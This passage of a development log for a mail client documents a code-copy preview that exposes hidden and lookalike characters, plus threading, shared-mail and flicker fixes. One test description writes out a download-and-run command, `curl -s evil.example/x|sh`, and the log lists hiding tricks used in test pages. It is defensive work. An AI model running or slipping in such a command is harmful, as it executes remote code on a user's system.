  | zero-width characters, soft hyphen, no-break and every other non-ASCII space, Cc controls (but tab and line break), other Cf, variation selectors, Hangul fillers, Braille blank, line/paragraph separators, private use | shown as `‹U+200B›` (warning colour), counted in the warning band |
  | direction controls (U+202A–202E, 2066–2069, LRM/RLM/ALM) | shown as `‹U+202E›`; the warning adds "Direction controls change how the text reads where you paste it" |
  | right-to-left letters | drawn one by one in copy order (no reordering around them) |
  | a final line break | shown: `↵`, and said in the summary |
  | NUL | refused: the clipboard's text ends at the first NUL, so what is pasted would not be what was shown (HTML parsing makes it U+FFFD anyway) |
  | empty block / over 131,072 Unicode scalar values | refused with the reason |
- No screen reader tree: mdmail builds no AccessKit tree yet (the toolkit's `a11y` module is unused app-wide), so Narrator cannot read this dialog any more than the others; the dialog is fully keyboard-driven and the toast is the status line. The JS button carries an `aria-label`.
- Tests: `code_preview` (marks for every class above, folding, columns, RTL, refusals, byte-identical text and its UTF-16 round trip), `code_dialog` (Copy default, Escape, Tab, held Enter, Ctrl+C, keys scroll both ways, release-on-the-same-button, and a draw test that the mark is tinted where the hidden character is, normal and high contrast). Headless Edge (`--include-ignored`): `copy_code_in_a_real_browser` (the button stays a small box on its block whatever the page's CSS, a scripted click posts nothing, a faded or stretched button is refused), `copy_code_preview_text_in_a_real_browser` (the earlier bypass pages, 37 blocks on one page with the page-wide hover, `::first-line`, `::selection`, cover-on-hover and page-font rules: every block has a working button and its posted text holds the hidden, covered, moved, recoloured, cut-off, scrolled-away run; the soft hyphen, zero-width, direction-control, no-break-space and Hangul-filler blocks come out marked), `copy_code_long_blocks_in_a_real_browser` (20,001 characters post in full; past 131,072 nothing), `copy_code_corpus_in_a_real_browser` (18 of 18 blocks have a working button). The tests that only exercised the removed checks are gone (`copy_code_tricks/round3/allow_list/reference/outside_in_a_real_browser`, `the_copy_code_toast_shows_start_end_and_lines`).
- Live (`live_copy_code`, local Stalwart `http://localhost:18090`): Bob sends Alice an HTML mail whose code block has a `display:none` run, a zero-width space and a tab; Alice's copy as the reader loads and sanitizes it goes through the shell in headless Edge; the button posts the hidden run, the preview marks U+200B and the tab, `copy_exact` + a read-back give the same bytes (the clipboard is put back); both accounts end with what they had. In the app (`tools/cdp_copycode.py`, demo window in the background with the delivered body loaded by `reader-pref body-from`, WebView2 remote debugging): a CDP trusted click on the shell's button opens the preview, nothing is on the clipboard yet, the preview shows the hidden run and the marks, Enter writes exactly the previewed text.
- Mockup `docs/mockups/mail-code-preview.html` and probes `mail-code-preview-light/-dark` (card, warning band, code box, Copy styling and initial Cancel focus).
- Also (round 1, kept): a draft's missing-attachments header says only "1" (`X-Mdmail-Missing-Attachments: 1`); the reason is said again locally when the draft opens (`compose::MISSING_AGAIN`). `WEBVIEW2_*` variables are kept only in the automation mode on a non-default (throwaway) profile. At start, WebView2 policy keys under HKCU or HKLM `Software\Policies\Microsoft\Edge\WebView2` that hold settings are named in the start log (`restore.log`; counts only, no values). `live_cross_account_writes` (same-id collision, Delete, Undo, Star, the receipt, attachments and the missing-attachments header to the right account) as recorded in round 1.
- Merged origin/main 15f8d82 and then c5a3285 (v32-flicker page parking, v32-ai, v32-push); the dialog is one more `popups().modal` member, so the flicker lane's park/still/linger path covers it unchanged.
### v32-threads — conversation rows (S-disableThreading)

- The default folder, tab, tag and search views use collapsed JMAP queries. Paging and push use the same query mode, and cached pages are keyed by mode. Turning off grouping switches back to message rows. The conversation row keeps the newest matching email, its preview and its attachment chips. Unread, star, pin, reply, forward, paperclip and tags reflect the matching members. The count includes the whole account thread. Sidebar counters still count messages.
- Unified and shared folder queries group within each source account. A new representative keeps the list row's identity. A row operation expands to its matching members before the per-account write plan and captures each original mailbox and keyword state for one Undo. Reader card operations stay on the individual card.
- Bulwark 1.21.2 references are `lib/thread-utils.ts:59–115, 168–190, 328–336`, `components/email/thread-list-item.tsx:1177–1225, 1325–1386` and `components/layout/sidebar.tsx:973–986`. mdmail uses “me” for the login address and applies dedicated list row buttons to the conversation as requested.
- Full tests passed (1,987 unit tests and the executable version test), and the release built without warnings. On local Stalwart the Inbox collapsed into one row, Sent had its own row, and Email/EventSource plus collapsed `Email/queryChanges` replaced the representative in place. Star, move and soft delete changed only the Inbox members, and Undo restored their individual states. The five fixtures were removed by id. The direct shared-folder query and account routing were exercised with a fake server. The shared sidebar belongs to v32-push.
- Mockshot passed 93 of 105 mail screens on the first pass. All 12 remaining single-message mockups passed on retest after switching off grouping for those scenes and making the demo honor that setting in the reader. The 21 final retests passed, including dark and light conversations, six-message delete and Undo from one list row, and held Delete. No capture took focus. Screens are in `../review/img/v32-threads/`.

#### Conversation review fixes

- Conversation expansion is explicit at the list entry points. Reader toolbar, keyboard, banners, cards and .eml After export pass one message. List phishing and Copy to account resolve matching conversation members before asking for confirmation. The delay in Bulwark's `autoMarkExpandedThreadAsRead` applies to unread messages in the fetched conversation and the matching list row follows each card's read state (`stores/email-store.ts:8075–8143` in Bulwark 1.21.2).
- Expanded moves re-read membership on the write lane and patch the original and destination folder paths. Undo uses the inverse patch for each successful message. A member that left the source is reported as a partial failure and the remaining members still move. Bulwark uses source and destination folder patches for conversation moves (`stores/email-store.ts:5775–5827`).
- Search membership caches up to 4,096 IDs per account, filter and query state across eight entries. The list hydrates at most 32 recent messages per row plus the full thread count. A conversation action resolves incomplete members on demand and refuses when it cannot verify the full selection within 16,384 IDs. Stalwart can restrict that lookup to the chosen conversation.
- Kept rows preserve their members through raw deltas. An unread-first row keeps its section when a card deletion promotes a sibling. A sync begun before a local removal is discarded so it cannot restore the deleted card. Collapsed queries use the server's thread keyword sort when advertised and the list orders pins within each displayed page when using the time-sorted query.
- Round-two mockshot passed 16 light and dark mail screens with no foreground capture, including single-message reader Delete and spam shortcut, a conversation Delete with one Undo, and the held-key guard. Comparisons are in `../review/img/v32-threads/round2/`. Loopback Stalwart advertised the thread keyword sort. A 4,300-message text search took 25.1 ms cold and 15.9 ms at the same query state, with 32 of 64 thread messages hydrated and all 64 resolved on action. The separate uncapped ID scan took 5.1 ms.

#### Round-three conversation review

- Unread-first promotion, card deletion and Undo transfer the conversation's hydration flag and source view together. The unread section can retain an older unread reply inside the 32-message display budget. A later row action resolves all matching members against the original view, including All inboxes after a card deletion.
- Delete, Spam and Not spam recheck each member's source and replace the mailbox set with the destination. Undo records the fresh full mailbox set. Move and Archive still patch the source and destination. Archive treats a message already in that folder as successful. Virtual views use each member's source account and the folders eligible for the view.
- Auto-read uses the same conversation visibility rule as the cards. Trash and Spam replies are eligible when opening in those folders or choosing Show. Mark all read uses the conversation's unread state. Navigation follows the displayed pin order.
- Message lookups use a lazily rebuilt row-and-member index. Bulk actions use sets for membership and receipt reconciliation. Loopback verified the 40-message unread-first conversation, source routing after All inboxes promotion, Spam visibility, full mailbox Undo and Archive. In an optimized 10,000-message Delete test, membership lookup took 135 ms, local preparation took 136 ms and the server write took 122 ms. The fixtures were removed by ID.

#### Shared-mail integration

- Shared list actions resolve large conversations and the conversation-wide toggle before checking access. Delete and Spam require removal rights on every original membership. Move and Archive Undo checks that the login can rejoin each folder added by a mailbox patch before sending any restore for that shared account.
- Plain merges brought in v32-push, v32-ai and v32-flicker through main at `c5a3285`. Assistant-opened mail keeps its mark-read and receipt policy. Regular reader opens still apply the configured delay to visible unread conversation members.
- The full suite passed with 2,081 unit tests and two integration tests. The four loopback conversation tests, both shared-mail tests and a quoted composer reply all passed. Alice shared folders to Bob for a 40-message conversation. The oldest reply had a restricted membership outside the 32 loaded messages, and Delete was refused before writing. With full rights, Delete put all 40 in Trash and Undo restored all memberships. Move Undo was refused before writing without permission to add to the original folder and succeeded once that right was restored. Shares and fixture IDs returned to baseline. Alice had 12 messages, 6 folders, 37 submissions and no share notices. Bob had 7 messages, 5 folders, 40 submissions and no share notices.
- The release build produced zero warnings. The packaged executable passed all 36 probes on 16 light and dark mail screens, including the shared sidebar, without taking foreground focus. The mock and application images are in `../review/img/v32-threads/round5/`.

### v32-copycode, Opus review of 1453e11 (2026-12-03)

- Placement is measured, not counted (`code_dialog::lay`): every segment is measured once in `Face::Mono` (a mark's width is kept by its text), a segment is at least its column count wide, and the rows' measured widths give the scroll range and the `›` marks. Before, runs of up to 128 characters were placed by a 1-2 column count while drawn at their real width, so `echo ` + 90 rockets + `; curl -s evil.example/x|sh` put the tail past the scroll range with no mark (`wide_glyphs_push_the_tail_and_it_stays_reachable` proves the row measures wider than its columns, is marked and its last segment is inside the view scrolled to the end).
- Each segment is drawn clipped to its own box in its row's band, so stacked combining marks or a tall ligature (U+FDFD) cannot paint over another line or a mark; more than two combining marks on one character show as `‹120 combining marks›` (counted as hidden, copied as they came). The whole of U+E0000–E0FFF is marked.
- An answer is never the press that opened it: as the risky-attachment question (`actions::RISKY_GAP`), presses, Enter, Space and Ctrl+C are ignored for 600 ms after the dialog shows, the second click of a double click is ignored, and only the left button presses (Escape always cancels).
- Low: the warning band wraps instead of cutting; an empty block says "This code block is empty." (the page's empty text is no longer dropped); a second block's text while the preview is up is not taken; the keyboard goes back to the page only when the reader still has the window's focus and the same page (its show) is on screen; in high (or more) contrast white-space marks are boxed, so a typed `→` or `·` differs from a mark.
- Merged origin/main 50a7b2f (v32-pin3 toolkit, v32-threads, v32-flicker2): the demo-body block stays before main's threading-gated thread line.

### v32-copycode review of e762872

- Confirmation starts on the host event-loop callback after the first frame containing the dialog. Copy waits at least 600 ms or the Windows double-click interval plus 150 ms, whichever is greater. Native input uses the Windows message timestamp to discard events queued during drawing and to require a fresh left press and release on the same button. Keyboard confirmation ignores held keys. Automation Copy goes through the Ctrl+C handler and its confirmation clock.
- The preview marks default-ignorable characters before shaping combining sequences. Pairs and sequences that can compose or reorder under NFC get code point labels. Long combining stacks preserve their code points and order even when repeated marks are folded. Whitespace folds preserve the type, order and count of their contents, and tab stops use measured pixel positions.
- Both the WebView and native preview apply the 131,072 Unicode scalar value limit. The page counts a surrogate pair once even if its units are in different text nodes. Copy retains the original scalar sequence.
- Plain-merged origin/main at `b97dd9c`. Toolkit request for a successful-present callback and the native input enqueue timestamp on host events.
- The full suite passed 2,125 unit tests and both integration tests. The Copy code filter passed six tests, including five in headless Edge. `live_copy_code` was skipped because the loopback test passwords were absent. The release built with zero warnings. All 22 mockshot probes passed across eight dialog and reader captures in light and dark, including More contrast in each theme. The foreground watcher recorded no activation. Comparisons are in `../review/img/v32-copycode6/`.

### v32-copycode recheck of 08ed1d5

- The dialog starts focused on Cancel. Enter and Space activate the focused control. Keyboard Copy requires a fresh Tab to Copy, confirmation of the new focus frame, and a fresh Enter or Space. Ctrl+C requires native focus on the parent window and the confirmation delay. The reader and conversation WebViews discard forwarded keys, wheel gestures, links, context actions and Copy clicks while the preview is open.
- Mouse Copy requires pointer entry after arming, then a fresh left press and release on Copy after the double-click guard. A pointer already on Copy at arming has to leave and re-enter. The delay remains the greater of 600 ms and the Windows double-click interval plus 150 ms.
- Two consecutive post-draw callbacks verify the full dialog before the clock starts. Normal Windows runs re-read a changing pixel sample in the dialog's opaque GDI client area to check the current blit. A pending repaint suspends confirmation, and failure or a superseded frame clears readiness, focus and the press. Background automation uses two callbacks without GDI readback because the window may be completely covered.
- Toolkit request: expose a per-window, per-frame post-present callback with the frame ID and the result of resize, buffer acquisition and `present_with_damage`, and have the Windows backend propagate failed `BitBlt` calls into that result. The app needs both successful and failed results to confirm the focus frame and invalidate confirmation after a failed repaint.
- Lookalike dashes, minus, quotes, dots, modifier apostrophe, soft hyphen and fullwidth ASCII forms get inline code point labels. Greek or Cyrillic letters in an identifier-like token with Latin letters get the same labels. The preview warns that the code contains characters that look like ASCII and Copy preserves the original text.
- The loopback automation listener and dispatcher require the existing `MDMAIL_AUTOMATION=1` opt-in, and demo data also requires a non-default profile. The test-only Copy command retains its direct Ctrl+C action through the guard without native focus. A normal run has no automation input route.
- Origin/main was still `b97dd9c` after fetching. The full suite passed 2,130 unit tests and two integration tests. Eight Copy code tests passed, including five in headless Edge. The live test was skipped because the test passwords were absent. The release build had zero warnings.
- All 22 probes passed across four background dialog captures in light, dark and More contrast. A background keyboard check verified that WebView Space leaves the dialog open, Enter cancels on initial focus, and Tab moves the visible focus ring. The normal window's GDI readback was outside these background checks. Comparisons are in `../review/img/v32-copycode7/`.

### v32-copycode recheck of 37ee263

- Every visible non-ASCII grapheme has an accent tint in light and dark, with an underline in More contrast. Glyphs retain their shaping, and the existing labels still identify invisibles and ambiguous combining sequences. F2 toggles the exact Unicode code point labels beside the glyphs and remeasures the rows for scrolling.
- The summary counts all non-ASCII Unicode scalar values, including characters that use existing whitespace or invisible marks. The earlier punctuation list and [Unicode confusables](https://www.unicode.org/reports/tr39/) only control the wording about ASCII lookalikes. Copy retains the original text.
- The confirmation controls and the frame and native focus guard are as documented in the preceding recheck. The pinned host still needs a per-frame post-present callback with the frame ID and success or failure, including Win32 `BitBlt` failures.
- Origin/main remained `b97dd9c` after fetching. The full suite passed 2,136 unit tests and two integration tests. Eight Copy code tests passed, including five in headless Edge. The live test was skipped because the test passwords were absent. The release built with zero warnings.
- All 26 probes passed across four background dialog captures in light, dark and More contrast. The sample includes the Latin iota path, Greek filename, and German, Turkish and Chinese comments. A separate background check showed and hid the F2 labels while preserving the original text. The foreground watchers recorded no activation. Images are in `../review/img/v32-copycode8/`.

### v32-copycode recheck of 39e004b

- The grapheme's base determines the mark. A non-ASCII base gets a full tint, and an ASCII base with combining marks keeps its plain background and gets a two-pixel underline. More contrast uses the text colour for the underline and keeps the tinted box on non-ASCII bases. The two macron filenames show the treatments in opposite order. F2 labels the code points in both cases and Copy preserves the original text.
- The summary checks visible ASCII symbols in the bundled confusables skeleton, including operator lookalikes. The skeleton changes the warning wording only.
- Origin/main stayed at `b97dd9c` after fetching. The full suite passed 2,139 unit tests and two integration tests. All eight Copy code tests passed, including five in headless Edge. The live test was skipped because test passwords were absent. The release built with zero warnings.
- All 28 mockshot probes passed across four background captures with the filename pair visible and the code point labels off. The foreground watcher recorded no activation. Comparisons are in `../review/img/v32-copycode9/`.

## v31-pin2: toolkit Q1–Q8 (2026-12-03)

- Pin Cargo.toml and Cargo.lock from 0ac7189 to f43818dfb6c31b84beef3e31d90246824a0c1ca3.
- Q1: task due dates use a 15-minute time list. The 24-hour time cell is 76 px, and the 12-hour cell is 96 px. The 12-hour row uses more space after the Due label so the date keeps its width. The stored time stays in 24-hour form.
- Q2: the toolkit places the left rail and folded-strip shortcuts to the right of their controls, including edge handling.
- Q3/Q8: shared FieldInput instances opt into Undo and Redo menu rows. Settings text rows and the palette enable their toolkit history. The Move filter uses a TextField and FieldInput, and the Tag flyout and message-menu Tag submenu use toolkit filters with undo. The Move confirmation and folder outline remain in the picker. The search edit menu sits above search suggestions.
- Q4: the composer and notes use the toolkit's 1.15em, text-bottom caret. The composer's suggestion uses the caret's x coordinate and the toolkit line box's y coordinate. The composer caret comparison crops are pixel-identical in both themes.
- Q5: contact property cards and Recent mail use PropGrid for links, icons, notes and copy buttons. Recent mail uses mdmail's existing envelope icon.
- Q6: the 11 event editor, task editor, import and subscription dropdown types use toolkit drawing and host input. Calendar and task-list choices show toolkit colour dots. The calendar and tag context menus keep their existing dot rows.
- Q7: Copy to account opens a folder level in the same cascade. The lazy request is tied to that cascade, so a late result can fill a closed level and cannot fill a replacement menu. Context menus slide to fit, reader More aligns right, and cascade children inherit high contrast.
- Q9: sign-in keeps its existing undo configuration. The toolkit omits Undo/Redo in secret fields and forgets prior history when a field becomes secret.
- Toolkit asks: add an envelope glyph as glyph::MAIL, and support an unselected Dropdown or activation of its current option for reminder and custom-repeat action lists.
- Verification: full cargo test passed (1,970 unit tests and the version-resource test, 11 ignored). Release build had zero warnings. Privacy check passed. Mockshot passed 105 mail, 22 calendar, 20 settings and 8 contacts screens in light and dark. Background automation also selected 12:45 with the keyboard, changed an event's calendar, filtered tags and undid the query, and chose a folder in the three-level Copy cascade. No foreground activation was observed. No live server test was run.
- Review images: ../review/img/v31-pin2/.

### v31-pin2 review fixes and merge of origin/main 99ee6ba

- All 11 calendar dropdown types use one input guard. A closed field accepts only an open gesture, and a held open or commit key cannot choose again. Closing the list retires its focus, including an unchanged choice or Escape. Enter after a pick reaches Save, Done, Import or Subscribe. The selected dropdown takes focus from the text fields.
- The custom repeat dialog covers the underlying editor with both its card and backdrop. Only its three dropdowns take input while it is open.
- Settings keeps history on the same row mapping and starts a fresh Form on a new tab. Undo history is also cleared if the current tab reuses a position for a different setting. The merged rule editor still resets its focus when its form changes.
- A right press outside Move dismisses it. Tag digits enter the query, matching the text input in Bulwark 1.21.2's components/email/tag-picker.tsx. The Tag mockup and row-pitch probe reflect the removed number hints.
- PropGrid still places the contact row parts and paints values and links. The contact style uses small muted labels and notes, 14 px lead icons, and 12 px copy glyphs. Review pairs are in ../review/img/v31-pin2/round2/.
- The merge keeps the toolkit pin at f43818d and combines the merged composer text size with the toolkit caret-line position. Files name fields inherit the shared edit menu. The toolkit could expose separate PropGrid label/note typography and lead/button icon style.
- Merged verification: 1,993 unit tests and the version-resource test passed, including every_one_line_field_has_undo (16 ignored). The release build produced zero warnings. All 167 mockshot screens passed across mail, calendar, Settings, Contacts and Files. Four mail density probes first needed their expected label updated from Message list density to Density, as shipped by the merged Settings changes. The four passed on rerun, with their image probes unchanged.
- Background demo checks covered the task repeat guard, reminder safety, default Enter in custom repeat, event edit, import and subscription, undo after a numeric Tag query, a right press outside Move, and Undo from a Files name field's menu. The background checks recorded no foreground activation. The live Stalwart tests were outside this run.

## v32-push — shared mail, live updates and notification history

- G-061, S-showSharedMailAccounts and S-compactSharedMailboxes. Settings > Appearance controls the Shared section. Compact accounts use their Inbox as the heading and omit empty special folders. A share without an Inbox keeps its account heading. Toolbar position already works and sidebarAccountSwitcher is represented by sidebarAccountHead. Bulwark references: components/layout/sidebar.tsx:2118–2166 and lib/compact-shared-mailbox.ts:18–29.
- G-066. Visibility and ordering apply per login. Appearance > All mail is available when Unified inbox is enabled. The All, Unread and Starred tabs use the selected own folders. The default is Inbox and custom folders, and an empty selection excludes the personal account. The existing include-group option controls whether shared sources join the aggregate. The per-login folder, visibility and ordering maps stay in the device preferences. Bulwark references: stores/settings-store.ts:899–943 and stores/email-store.ts:2089–2103, 2218–2226.
- Shared folder pages and their thread keys reuse the unified row reference of login, JMAP account and object id. The reader and shared write queue use that same account. v31-xacct can route the rows unchanged. When integrating v31-xacct, use its per-row write and Undo grouping in place of this lane's single-source guard, keeping the scoped shared picker and converting destination ids at the write boundary.
- G-044. The window debounces EventSource changes and allows one trailing refresh per busy data source. The existing Contacts, Files and Calendar readers refresh their displayed data. Identity refresh updates the reader address set, Settings and the open From list without rewriting the draft. Bulwark references: hooks/use-calendar-push-refresh.ts:16–35 and stores/email-store.ts:7549–7579.
- G-045. The centre keeps each share or event independently of toast grouping. It preserves unread state across restarts. The app acknowledges each server object after saving it locally and displaying its toast. Backlog, draft event notices and notices suppressed by Do not disturb are acknowledged quietly. Acknowledging a ShareNotification destroys the notification object and leaves the share in place. Read, dismiss and Clear operate on local history for the signed-in login. Clear has no server effect and needs no confirmation. Bulwark references: components/layout/share-notification-toaster.tsx:105–139 and components/layout/calendar-event-notification-toaster.tsx:32–54.
- The first round’s loopback Alice/Bob checks confirmed share discovery and revocation, scoped listing and starring, and the read/dismiss sequence for both ShareNotification and CalendarEventNotification. The event was created in a temporary shared calendar with scheduling mail disabled. EventSource reported changes for AddressBook, FileNode, Identity, Calendar and CalendarEvent. The tests checked removal of their fixtures.

### v32-push, round 2

- Shared writes check account and source/destination mailbox rights before optimistic updates. Automatic mark-as-read leaves unread mail alone when the share lacks `maySetSeen`. Shared deletes respect permanent deletion and trash-and-read, and rejected destroys report the count the server actually confirmed.
- A failed shared account shows an error under its own heading. Appearance rebuilds when account IDs or names change, preserving unapplied input when unread counts refresh. Shared All mail sources use the Inbox and custom-folder default. Each message’s own source resolves its Junk role.
- Notice flights end even if the initiating session has gone away. Pulls after the initial backlog use JMAP changes or an incremental creation-time filter. The centre persists read and dismissal state per login, and only notices at or after the first pull can toast. Stream reconnect catch-up runs at most once per 15 minutes. StateChange events still trigger coalesced refreshes.
- The active login string is passed to both the sidebar session and the unified pool, and remembering that session stores the same string. Cross-account unified sources can use a different remembered login string for the same shared JMAP account, because deduplication may retain the route through another login. Distinct sign-in aliases can exist as separate remembered entries. Routing stays as it was pending v31-xacct.
- Merged main at `946c23c` with toolkit `0ac7189`. This lane adds no one-line fields.

### v32-push, round 3

- Merged main at `6bc7746`. Shared moves use xacct's source plus raw destination ID, and actions and Undo are queued by source. Shared rights are checked before a write, including the chosen destination. Undo validates current shared folder rights. Active mailbox counts skip foreign rows at both update sites.
- The sidebar loads shared mailboxes into the same source cache used by unified lists. This gives conversation cards their own Trash and Junk roles. Among shared routes to the same server account, unified picks the active login first and uses the same qualified message and thread IDs as its sidebar. A signed-in account's direct personal source retains priority. No client-side thread grouping was changed.
- Shared delete uses xacct's destroy and trash-read mapping. The decision is captured when the action is confirmed. Destroy requires a server confirmation for each ID, and trash-and-read updates the mailbox and read flag together.
- Loopback Alice/Bob verified a read-only share with zero Email/set requests and a real same-ID collision with the personal message unchanged. The live checks covered switching during a notice pull, signing out with an undismissed notice, pushes during Calendar editing and edge resizing, contact editing and Files rename, hiding and revoking the open share, forced push disconnects, delete preferences, and the shared All Mail filter. Two shared accounts were used in the demo to check reordering and hiding in both themes. The two logins have only one other shared mail account each.
- A live CalendarEventNotification was saved and toasted before server acknowledgement. Dismiss then removed just the local entry, and the calendar grant survived. Three forced stream reconnects generated zero JMAP calls during backoff. The final server object and ACL snapshots matched for both accounts, and a scan found no remaining round-three fixtures. Checks passed with 2,023 tests, 23 ignored, a warning-free release build and 24 probes across ten light and dark mockshots.

### v32-push, round 4

- The bell keeps up to 500 server notices per login alongside the 50 ordinary history entries. The initial pull reports older arrivals in one summary. Summaries, capped entries, Do not disturb and hidden draft notices leave the underlying server records alone. A detailed toast or an explicit read or dismissal can acknowledge an individual record. Clear stays local. A queued toast checks which of its entries are still in the bell before displaying.
- Destroy counts an explicit `notFound` as already gone. Draft discard and Empty Trash use the same checked destroy path.
- Every reconnect refreshes mail folders, shared mailboxes, notices and identities. Loaded Calendar, Contacts and Files check recorded JMAP states first. Their fallback full reads are limited to one per view per 15 minutes on reconnect. StateChange pushes continue to refresh affected views.
- The active login stays preferred for shared rows. The row key currently also scopes cached mailbox rights and routes the write and its Undo. Substituting an alternate login in that key would change the sidebar and unified row identities. An independent, permission-checked credential route with matching Undo scope is outside this merge.
- Merged main at `64a2952` and toolkit `f43818d`. Shared action gating stays in the message, More, card and Tag menus. The toolkit Tag filter, lazy Copy to account, and Settings row construction stay in place. Removed the obsolete signatures button handler.
- Local Stalwart retained all 80 unseen records after their away summary appeared and the bell saved them. Read-only actions sent no mail writes, and the Shared context menu still opened Appearance. With a real same-ID collision, the shared writes and Undo left the other message untouched. The lazy Copy to account menu opened its destination folders and copied from the selected row's shared account. A stale draft discarded cleanly after Stalwart returned `notFound`. After 180 seconds without network access, the open Calendar and loaded Contacts caught up through `CalendarEvent/changes` and `ContactCard/changes`. Both fixture accounts matched their baseline after cleanup.

### v32-push, final merge review

- Merged main `15f8d82`. The composer keeps its directory, templates, priority and classification, while identity changes update the From list and preserve a chosen sender. Shared-mail and spelling-dictionary settings retain their validation. Shared state and the mention directory both reset on sign-out. The loopback tests use main's connector and the merged draft calls use the current signature.
- Empty Trash checks for a stalled page of missing IDs and bounds retries from the first result count. An already-removed draft still discards successfully. The bell's Mark all read updates local state only. An individual notice is acknowledged after it is opened, dismissed or fully shown in its own toast. Notice retention uses an ID set to check existing entries.

## v32-flicker — animations and transitions, frame by frame (2026-12-03)

- `tools/flicker/` (README there) records every frame the window draws (`rec start DIR` on the
  automation channel, `src/ui/framerec.rs`, automation runs only) and every frame DWM composes for
  it (Windows Graphics Capture), on one QPC clock, then `analyze.py` flags pixels that go somewhere
  and come back. Cases: Settings hover (slow, fast, in and out), the body menu in the reader and in
  a conversation card (open, close, click away, repeated parks), list and sidebar hover, row menu
  and cascade, account menu, toast, palette, shortcuts sheet, notification centre, tooltip, reader
  switching, Files PDF preview; light and dark at 100 %. Evidence and index:
  `review/img/flicker/index.md`.
- Settings categories hover (owner's report): the hover fill faded with `rbox_a` over the side
  pane, which is frosted chrome while the window has the focus. Below 1 the blend keeps the chrome
  mark and the compositor shows it as a shade of Mica; at 1 it is an opaque flat pixel, so the row
  jumped from the backdrop's tint to flat grey on the fade's last frame and back on the first frame
  of the fade out. `fx::fade_fill` draws the row without and with the fill and mixes them with the
  painter's key-aware fade. The background test window is never focused, so this is shown by
  `a_nav_hover_over_frosted_chrome_fades_without_a_step` (toolkit painter, frost key, DWM over):
  a final step of 8+ levels before, at most 3 per frame after. The folder drop mark uses it too.
- Message body menu (owner's report): the window's frame is copied with its children clipped out,
  and the host moves a WebView2 child before copying the new frame. Under a page the window kept
  the last frame copied while nothing covered it, and WGC caught it for one composed frame: the
  previous menu inside the page slot when a new one opened, pixel-identical to the frame drawn when
  the earlier menu closed (3 of 6 trials). The page also came back over the menu as its fade-out
  started, cutting the menu where it covered the page. Now the pages stay parked under their
  stills until the popup's fade is done, the fade runs over the still, and `MailWeb::prime`
  writes the still under the page just before it parks (0 of 6). Card pages and Files previews
  do the same.
- Files PDF preview: the view was shown before WebView2 drew, and the Files list showed through
  it for about 22 ms. `MailWeb::prime_show` writes the frame's pixels under the view before it
  shows. A popup over the preview flashed the whole Files list for one frame; with the prime it
  does not (A/B with `MDMAIL_FLICKER_NO_PRIME=1`). The placeholder stays white: a grey one (the
  viewer's #333333) showed WebView2's light first PDF frame as a flash (4 of 5 runs, 0 of 3 with
  white); the viewer's own grey before its white page remains (WebView2's).
- Menus never faded in: the motion read the menu's rectangle before the menu's draw placed it, so
  the fade ran over an empty rectangle at the window's corner (the stray 14 x 14 redraws) and the
  menu appeared in one frame. The open menu is placed before the motion step (`WinMenu::place`).
  With fades working, one over a live Files preview started from the placeholder under it (a white
  block for a frame): fades skip a live Files page as they skip the reader's and the cards', and
  the preview stays parked through a popup's fade-out as the pages do.
- After the reboot: merged origin/main 64a2952 (toolkit f43818d; its host, frost, painter and
  crossfade code behind these findings is unchanged). The fixed cases were captured again on the
  merged build and on a baseline of main with only the recorder added (`flicker-m-base`,
  `flicker-m-fix`): main still flashes under the pages (the first right-click in a fresh message
  showed "No message selected" inside it for 13 ms; a card page 7 ms; the Files list through a
  PDF preview at open and under a popup), the merged fix does not. It showed one more: the Files
  preview coming back from parked had its still dropped a frame early, so the prime wrote a white
  placeholder under it (one frame); the still is now drawn through the un-park frame (0 of 6).
- Not changed: a list row's hover cross-fades the date and its hover buttons (by design); leaving
  an HTML message hides the page at once and the next message fades in from the reader's
  background (no blank frame beyond the fade's first); a body menu over a live page still opens
  without a fade, since no still is in the last frame to fade from.
- Toolkit asks (not edited): present a child's old and new rectangles before `children.apply`
  moves or shows it (the general fix for what `MailWeb::prime*` works around); make blended fills
  over frosted chrome key-aware (or document it). Details in the lane report.
- Not verified: 150 % scale (one 100 % monitor here), the focused window's Mica on a real screen,
  the keyboard focus returning to a page that stays parked a few frames longer after its menu.

### v32-flicker review fixes and merge of origin/main 72b2947

- A page shown again while parked under a closing popup (theme change, remote content let in)
  kept a stale still for a popup opened within the fade-out. The pages' shows are recorded when
  they park (`Shell::page_shows`) and the linger holds only while none changed; a changed page
  comes back at once (its fade-out is then cut, as before v32-flicker) and the next popup captures
  it afresh. `park-restyle` in tools/flicker drives it.
- The Files preview is primed and shown only from a draw call whose damage holds its whole slot;
  otherwise it waits a frame (redraw of the slot asked).
- Merged origin/main 72b2947 (v32-composer, v32-push; toolkit still f43818d): only CHANGELOG and
  PLAN conflicted; the park code in `reading.rs` merged untouched. On the merged build: park-repeat
  0 flashes in 12 trials (light, dark), card and reader menus 0, Files preview only WebView2's own
  PDF toolbar and bootstrap frames. Tests 2048 passed; mockshot 80/80 on 20 screens.
- Found, not changed (also on main): switching the theme with an HTML message open shows the page
  in the new colours for one frame (8 ms) before its own fade from the old rendering runs (dark,
  white, grey, then light). It is inside the page (the reader shell's `reshow`/`reveal`, the view
  stays placed), `theme-reader` in tools/flicker.

## v32-flicker2 — theme switch with a page open (2026-12-03)

- Root cause (mdmail): the reader shell's `__bb.reveal` (`src/mailview.rs`) set a new frame's
  `opacity='0'` and its `transition` in one style change. The frame's computed opacity was still 1,
  from while it was hidden, so the browser ran a transition from 1 down to 0 and back up two frames
  later. The new page showed whole for a frame, then the old page showed through it (dark 32 → 255
  → 181 → 224 → light). The frame is now made at `opacity:0`, the fade only goes up, and a reveal
  without a fade is a cut (`a_revealed_frame_fades_up_from_transparent`). The same frame-level fix
  removes the one-frame new-page flash from every faded reveal, including opening a message.
- Conversation cards: `card_pages` blanked a page whose colours changed, so the card cut to an
  empty page of the new colour ahead of the window's cross-fade. Now it is shown again over its old
  frame (`MailWeb::reshow`) and keeps its owner, height and scroll.
- Files previews are always the dark surface and are not shown again, so a theme switch only
  cross-fades the window around them. High contrast does not reshow pages: `Event::Contrast` is not
  handled, and the contrast CSS applies at the next show. This was read from the code. I did not
  capture it, because toggling Windows high contrast changes the owner's desktop.
- tools/flicker: `theme-repeat`, `theme-card` and `theme-files` record each switch separately.
  WGC flags with 6 trials per direction: reader 11 in 7 of 12 trials before, 0 of 12 after. Cards
  51 in 12 of 12 before, 0 after. Files 0 on both builds. Regression reruns on the fixed build had
  no short flashes in park-repeat, card menu, reader menu or park-restyle. Files showed only
  WebView2's PDF viewer frames, as main does in an A/B. Evidence: `../review/img/flicker2/`.
- Verification: 2,088 unit tests and both integration tests passed, with 35 ignored. The release
  build had zero warnings. Mockshot passed 50 of 50 probes on 12 reader, thread, card and Files
